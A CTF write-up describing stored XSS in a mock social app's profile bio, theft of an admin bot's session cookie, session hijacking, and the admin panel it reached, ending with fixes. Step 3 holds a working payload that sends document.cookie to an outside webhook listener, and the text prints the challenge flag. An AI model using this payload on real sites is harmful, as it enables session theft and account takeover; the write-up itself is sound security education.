# Stored XSS & Session Hijacking Writeup

Writeup for a CTF challenge (`tweeter.umdctf.io`) where I found a stored XSS bug in a user profile bio, stole the admin bot's session cookie, hijacked its session, and reached the admin dashboard.

## Environment

- **Target:** `tweeter.umdctf.io` (mock social media web app)
- **Issues found:** Stored XSS, broken access control, plaintext password storage
- **Tools:** Safari Web Inspector, Webhook.site, JavaScript

## Walkthrough

### 1. Finding the XSS Vector

In the main feed, `<script>` tags inside posts were escaped and rendered as plain text. Assuming the app sanitized post bodies but missed profile fields, I tested `<img src=1 onerror="alert('alert!')">` in my username (didn't fire) and then in the **Bio** field under Settings. Viewing my profile triggered the alert, confirming stored XSS.

<img width="1912" height="966" alt="7" src="https://github.com/user-attachments/assets/99275461-6322-4139-b00b-bcaeb8dd1ed5" />

### 2. Identifying the Target

Some accounts on the feed had a blue username and checkmark, and a sidebar panel mentioned a "Blue" tier with "TBD" benefits. Since the challenge had an automated Admin Bot that visits reported profile links, stealing the bot's session cookie was the clearest path to see what those accounts had access to.

<img width="2526" height="1371" alt="8 blue why? " src="https://github.com/user-attachments/assets/584d407f-c25d-4d01-a8c3-59ad3d65a9c5" />

### 3. Stealing the Admin Cookie

I updated my Bio payload to send `document.cookie` to a Webhook.site listener:

```html
<img src=x onerror="fetch('https://webhook.site/[ID]?cookie=' + encodeURIComponent(document.cookie))">
```

I then submitted my profile URL to the Admin Bot portal.

<img width="1920" height="973" alt="10" src="https://github.com/user-attachments/assets/d48a8801-e243-4605-8dcf-c1c3909ecce9" />

Webhook.site logged the bot's GET request with its Base64-encoded session cookie: `user=f8xEiBYXNPEjKnoB4lu+uiO4NoWPdhjDtvKoOWcSdzg%3Dadmin`.

<img width="1918" height="969" alt="11" src="https://github.com/user-attachments/assets/f3fbaaa3-3fdd-461a-ba42-028446fe258c" />

### 4. Session Hijacking

Swapping the cookie in Safari Web Inspector on my existing logged-in session failed on refresh, likely because the active session state conflicted with the injected cookie. Creating a fresh account, replacing its cookie with the admin cookie before browsing, and refreshing worked.

<img width="1920" height="1080" alt="image (2)" src="https://github.com/user-attachments/assets/10d8ec67-3bc5-4d48-83d3-b16fda0451ce" />

### 5. Admin Access & Impact

Refreshing with the admin cookie added **Admin Panel** and **Manage Users** to the top nav.

<img width="1920" height="1080" alt="image (4)" src="https://github.com/user-attachments/assets/f576a6e3-374e-441b-ad82-74fb1dee9887" />

Opening **Manage Users** revealed both the CTF flag (`flag{now_pay_44_billion_dollars_to_become_ceo}`) and the plaintext passwords of every registered user.

<img width="1920" height="1080" alt="Image February 21, 2026 - 6_24PM (1)" src="https://github.com/user-attachments/assets/a40cfd43-1c82-42ef-948f-761902d5623c" />

## Fixes

1. **Escape all user fields:** HTML-encode profile fields (like bio and username) before rendering them, not just post bodies.
2. **Set `HttpOnly` on session cookies:** Stop client-side JavaScript (`document.cookie`) from reading session tokens.
3. **Hash passwords:** Store salted password hashes (e.g., bcrypt or Argon2) instead of plaintext.
